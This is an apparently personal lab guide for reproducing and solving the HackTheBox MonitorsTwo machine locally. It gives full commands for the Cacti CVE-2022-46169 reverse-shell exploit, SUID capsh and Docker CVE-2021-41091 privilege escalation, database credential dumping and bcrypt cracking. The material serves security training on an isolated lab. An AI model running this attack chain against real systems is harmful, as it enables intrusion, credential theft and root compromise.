# MonitorsTwo Local Lab Guide (No VM Required)

## 🎯 Objective
Run and solve the HTB MonitorsTwo lab directly on your Linux host to understand:
1. CVE-2022-46169 (Cacti RCE)
2. Docker container escape techniques
3. CVE-2021-41091 (Docker privilege escalation)

## ⚠️ CRITICAL SECURITY WARNING

This lab contains:
- **Unauthenticated RCE vulnerability** in the web application
- **Intentionally vulnerable Docker configuration**

### Safety Measures YOU MUST TAKE:

1. **Network Isolation**: The lab binds to `127.0.0.1:8080` ONLY
   - DO NOT change this to `0.0.0.0:8080` 
   - DO NOT expose via port forwarding
   - Access ONLY from localhost

2. **Firewall**: Ensure your firewall blocks external access to port 8080

3. **Time-box**: Shut down the lab when not actively practicing

4. **Host Protection**: This runs on YOUR actual system (not a VM)

---

## 📋 Prerequisites

### Check Docker Version
```bash
docker --version
```

**For CVE-2021-41091 to work, you need Docker Engine < 20.10.9**

If your version is >= 20.10.9, the final privilege escalation won't work. You have options:
- **Option A**: Learn the first 90% (RCE → container escape → credential dumping → SSH)
- **Option B**: Downgrade Docker (risky on production systems, see Appendix)
- **Option C**: Use the VM method from your original setup

### Required Tools (for exploitation)
```bash
# Install these on your HOST system (not in containers)
sudo apt update
sudo apt install -y \
    nmap \
    dirsearch \
    gobuster \
    hashcat \
    mysql-client \
    python3 \
    python3-pip \
    git \
    curl \
    netcat
```

---

## 🚀 Part 1: Setup the Lab

### Step 1: Navigate to Lab Directory
```bash
cd /home/ozuna/Labs/htb-monitorstwo-lab/lab
```

### Step 2: Check Docker Compose File
```bash
cat docker-compose.yml
```

Verify the Cacti port binding shows:
```yaml
ports:
  - "127.0.0.1:8080:80"  # ← MUST have 127.0.0.1 prefix
```

### Step 3: Start the Lab

**Method A: If you have the backup images** (faster)
```bash
# Load pre-built images
docker load -i backups/monitorstwo-images.tar

# Start database
docker compose up -d db

# Wait for DB to be ready (20-30 seconds)
sleep 30

# Restore the database with marcus already configured
docker compose exec -T db sh -c 'exec mariadb -uroot -proot_cacti' < backups/monitorstwo-database.sql

# Start Cacti
docker compose up -d cacti
```

**Method B: Build from scratch** (if no backup)
```bash
# Build the Cacti image
docker compose build

# Start everything
docker compose up -d

# Wait 60 seconds for initialization
sleep 60

# Check status
docker compose ps
```

### Step 4: Verify Lab is Running
```bash
# Check containers are up
docker compose ps

# Test web access
curl -I http://127.0.0.1:8080/cacti/
```

You should see HTTP 200 response.

---

## 🎓 Part 2: Solve the Lab (Attack Chain)

### Phase 1: Reconnaissance

#### 1.1 Add Hostname (optional, for realism)
```bash
echo "127.0.0.1 monitorstwo.htb" | sudo tee -a /etc/hosts
```

#### 1.2 Port Scanning
```bash
# Scan localhost (simulating external scan)
nmap -sC -sV -p- 127.0.0.1

# You should see port 8080 open (HTTP)
```

#### 1.3 Web Enumeration
```bash
# Directory enumeration
dirsearch -u http://127.0.0.1:8080/cacti/ -i 200,301,302,303

# Or use gobuster
gobuster dir -u http://127.0.0.1:8080/cacti/ \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php
```

**Key findings**:
- `/cacti/` - Main login page
- `/cacti/docs/` - Documentation
- Cacti version visible in page source or CHANGELOG

#### 1.4 Identify Cacti Version
```bash
curl -s http://127.0.0.1:8080/cacti/ | grep -i "version"
# Or check
curl -s http://127.0.0.1:8080/cacti/docs/CHANGELOG
```

**Expected**: Cacti 1.2.22

---

### Phase 2: Initial Access - Default Credentials

#### 2.1 Test Default Login
1. Open browser: `http://127.0.0.1:8080/cacti/`
2. Try credentials:
   - Username: `admin`
   - Password: `admin`

✅ **Success**: You should get admin panel access

**Understanding**: Many installations use default credentials that admins forget to change.

---

### Phase 3: Remote Code Execution (CVE-2022-46169)

#### 3.1 Research the Vulnerability
```bash
# Search for the CVE
searchsploit cacti 1.2.22

# Or search online
# CVE-2022-46169: Unauthenticated Remote Code Execution
```

#### 3.2 Download Exploit
```bash
cd ~/Downloads
git clone https://github.com/FredBrave/CVE-2022-46169-CACTI-1.2.22
cd CVE-2022-46169-CACTI-1.2.22
```

#### 3.3 Setup Listener
```bash
# In a NEW TERMINAL, start netcat listener
nc -lvnp 4444
```

#### 3.4 Execute the Exploit
```bash
# In the ORIGINAL TERMINAL
python3 CVE-2022-46169.py -u http://127.0.0.1:8080/cacti --LHOST=127.0.0.1 --LPORT=4444
```

✅ **Success**: Check your netcat terminal - you should have a shell as `www-data`

**Understanding**: This vulnerability allows unauthenticated attackers to execute arbitrary commands through a flaw in the remote_agent.php endpoint.

---

### Phase 4: Container Discovery & Enumeration

#### 4.1 Identify You're in a Container
```bash
# In your reverse shell
ls -la /
# Look for .dockerenv file

cat /.dockerenv
# Empty file = you're in Docker

hostname
# Should show a container ID like "a1b2c3d4e5f6"

ip addr
# You'll see container network (usually 172.x.x.x)
```

#### 4.2 Enumerate the Container
```bash
# Check current user
id
# uid=33(www-data) - low privilege

# Find SUID binaries
find / -perm -4000 2>/dev/null

# Look for interesting files
ls -la /
cat /entrypoint.sh
```

**Key Finding**: SUID binary `/usr/sbin/capsh` (or similar path)

---

### Phase 5: Container Privilege Escalation

#### 5.1 Research SUID Escalation
Visit GTFOBins: https://gtfobins.github.io/gtfobins/capsh/

#### 5.2 Exploit capsh SUID
```bash
# In your reverse shell, find exact path to capsh
which capsh
# Or
find / -name capsh 2>/dev/null

# Execute the GTFOBins payload
/usr/sbin/capsh --gid=0 --uid=0 --
```

✅ **Success**: Check your prompt
```bash
id
# uid=0(root) gid=0(root) - YOU ARE ROOT in the container!
```

**Understanding**: `capsh` is a capability testing tool. With SUID bit set, it allows unprivileged users to change their UID to 0 (root).

---

### Phase 6: Database Credential Harvesting

#### 6.1 Find Database Configuration
```bash
# You're now root in the container
cat /entrypoint.sh
# Shows: mysql --host=db --user=root --password=root_cacti

# Or check Cacti config
cat /var/www/html/cacti/include/config.php
```

**Credentials found**:
- Host: `db`
- User: `root`
- Password: `root_cacti`
- Database: `cacti`

#### 6.2 Connect to Database
```bash
# Test connection
mysql --host=db --user=root --password=root_cacti -e 'show databases;'
```

#### 6.3 Dump User Credentials
```bash
# List tables
mysql --host=db --user=root --password=root_cacti cacti -e 'show tables;' | grep user

# Dump user_auth table
mysql --host=db --user=root --password=root_cacti cacti -e 'select * from user_auth;'
```

**Expected output**:
```
id | username | password (bcrypt hash) | ...
1  | admin    | ...
2  | guest    | ...
3  | marcus   | $2y$10$vcrYth5YcCLlZaPDj6PwqOYTw68W1.3WeKlBn70JonsdW/MhFYK4C | ...
```

#### 6.4 Extract Marcus's Hash
```bash
mysql --host=db --user=root --password=root_cacti cacti \
  -e "select username,password from user_auth where username='marcus';" \
  | grep marcus | awk '{print $2}' > /tmp/marcus_hash.txt

cat /tmp/marcus_hash.txt
```

**Understanding**: Web applications store password hashes, not plaintext. We need to crack this hash offline.

---

### Phase 7: Hash Cracking

#### 7.1 Transfer Hash to Host
```bash
# In container shell
cat /tmp/marcus_hash.txt
# Copy the hash

# On your HOST machine (new terminal)
echo '$2y$10$vcrYth5YcCLlZaPDj6PwqOYTw68W1.3WeKlBn70JonsdW/MhFYK4C' > ~/marcus_hash.txt
```

#### 7.2 Identify Hash Type
```bash
hashid ~/marcus_hash.txt
```

**Result**: bcrypt / Blowfish

#### 7.3 Crack with Hashcat
```bash
# Hashcat mode 3200 = bcrypt
hashcat -m 3200 ~/marcus_hash.txt /usr/share/wordlists/rockyou.txt

# Or if you don't have rockyou.txt
# Download it first:
# wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
```

✅ **Success**: Password should be revealed as `funkymonkey`

**Understanding**: Bcrypt is slow by design (security feature), but weak passwords can still be cracked with wordlists. The writeup's password is in rockyou.txt.

---

### Phase 8: SSH Access as Marcus

#### 8.1 Identify SSH Target
The original box ran SSH on port 22 of the main host. In our local lab:

**Check if marcus user exists on YOUR host**:
```bash
# On your HOST machine
id marcus 2>/dev/null
```

If NO (expected): The lab needs a marcus user created.

#### 8.2 Create Marcus User (Lab Setup)
```bash
# On your HOST machine
sudo useradd -m -s /bin/bash marcus
sudo passwd marcus
# Enter password: funkymonkey
```

#### 8.3 SSH as Marcus
```bash
ssh marcus@localhost
# Password: funkymonkey
```

✅ **Success**: You should have SSH access as marcus

**Understanding**: Password reuse across services is common. Database credentials often match SSH/system passwords.

---

### Phase 9: Host Privilege Escalation (CVE-2021-41091)

#### 9.1 Check Docker Version
```bash
# As marcus user
docker --version
```

**Required for exploit**: Version < 20.10.9

If your version is **>= 20.10.9**, this exploit won't work (the vulnerability was patched). You can still learn the technique conceptually.

#### 9.2 Download the Exploit
```bash
# As marcus
cd ~
git clone https://github.com/UncleJ4ck/CVE-2021-41091
cd CVE-2021-41091
chmod +x exp.sh
```

#### 9.3 Understand the Vulnerability

**The flaw**: Docker Engine < 20.10.9 sets overly-permissive permissions on overlay2 "merged" directories:
- Containers run from `/var/lib/docker/overlay2/<container-id>/merged/`
- Due to the bug, these directories are world-readable/executable
- If a SUID binary exists in a container, an unprivileged host user can:
  1. Find the container's merged directory
  2. Execute the SUID binary from the host
  3. Gain root on the HOST (not just container)

#### 9.4 Prepare the Container
You need to place a SUID `/bin/bash` in the container first:

**Option A: From your existing reverse shell** (if still active):
```bash
# In the container as root
chmod u+s /bin/bash
ls -la /bin/bash
# Should show: -rwsr-xr-x (SUID bit set)
```

**Option B: If shell died, get a new one**:
```bash
# On HOST, exec into the running container
docker exec -it $(docker ps -q --filter ancestor=lab-cacti-portable:1.2.22) /bin/bash

# Now as root in container
chmod u+s /bin/bash
exit
```

#### 9.5 Run the Exploit
```bash
# As marcus on HOST
cd ~/CVE-2021-41091
./exp.sh
```

The script will:
1. Find the Docker overlay2 merged directory
2. Locate the SUID `/bin/bash` you created
3. Execute it to gain root

#### 9.6 Trigger Root Access
```bash
# The script output will show a path like:
# /var/lib/docker/overlay2/abc123.../merged/bin/bash

# Execute the SUID bash
/var/lib/docker/overlay2/<the-path-from-script>/merged/bin/bash -p

# Check privilege
id
# uid=1001(marcus) gid=1001(marcus) euid=0(root) egid=0(root)
# You have EFFECTIVE root!

whoami
# root
```

✅ **Success**: You are now root on the HOST system (not just the container)

**Understanding**: This is a **container escape** vulnerability. It demonstrates why keeping Docker updated is critical for security.

---

## 🎯 Lab Complete! What You Learned

### Technical Skills
1. **Web Application Enumeration**: Directory scanning, version identification
2. **Exploit Research**: Finding and understanding CVEs
3. **Reverse Shells**: Setting up listeners and exploiting RCE
4. **Linux Privilege Escalation**: SUID abuse, capability exploitation
5. **Database Exploitation**: Credential dumping, SQL queries
6. **Password Cracking**: Hash identification, hashcat usage
7. **Container Security**: Docker enumeration, escape techniques
8. **CVE Chaining**: Combining multiple vulnerabilities for full compromise

### Attack Chain Summary
```
1. Default Creds (admin:admin)
   ↓
2. CVE-2022-46169 (Cacti RCE)
   ↓
3. www-data shell in container
   ↓
4. SUID capsh → root in container
   ↓
5. Database access (root:root_cacti)
   ↓
6. Dump marcus hash from user_auth
   ↓
7. Crack hash → funkymonkey
   ↓
8. SSH as marcus
   ↓
9. CVE-2021-41091 (Docker escape)
   ↓
10. ROOT on host system
```

---

## 🧹 Cleanup & Shutdown

### Stop the Lab
```bash
cd /home/ozuna/Labs/htb-monitorstwo-lab/lab
docker compose down

# Or to also remove volumes (deletes database)
docker compose down -v
```

### Remove Marcus User (optional)
```bash
sudo userdel -r marcus
```

### Remove /etc/hosts Entry
```bash
sudo sed -i '/monitorstwo.htb/d' /etc/hosts
```

---

## 📚 Additional Learning Resources

### CVE Details
- **CVE-2022-46169**: https://nvd.nist.gov/vuln/detail/CVE-2022-46169
- **CVE-2021-41091**: https://nvd.nist.gov/vuln/detail/CVE-2021-41091

### Tools Documentation
- **GTFOBins**: https://gtfobins.github.io/ (SUID/sudo/capability abuse)
- **Hashcat Wiki**: https://hashcat.net/wiki/
- **Docker Security**: https://docs.docker.com/engine/security/

### Practice More
- HackTheBox: https://www.hackthebox.com/
- TryHackMe: https://tryhackme.com/
- VulnHub: https://www.vulnhub.com/

---

## 🐛 Troubleshooting

### "Connection refused" on port 8080
```bash
# Check if containers are running
docker compose ps

# Check logs
docker compose logs cacti
docker compose logs db

# Restart
docker compose restart
```

### "Hash not cracking"
- Ensure you copied the full hash (starts with `$2y$10$`)
- Try with `--force` flag: `hashcat -m 3200 --force hash.txt rockyou.txt`
- Verify hash type: `hashid hash.txt`

### "exploit.sh not finding merged directory"
- Ensure the container is running: `docker ps`
- Verify SUID bash exists in container: `docker exec <container_id> ls -la /bin/bash`
- Check your Docker version: Must be < 20.10.9 for the exploit to work

### "Permission denied" accessing Docker
```bash
# Add yourself to docker group
sudo usermod -aG docker $USER
# Log out and back in for changes to take effect
```

---

## ⚠️ Final Security Reminder

This lab is for **educational purposes only**:
- Only run on isolated systems
- Never scan/exploit systems you don't own
- Understand your local laws regarding security research
- Keep the lab shut down when not in use

**Happy Hacking! 🚀**
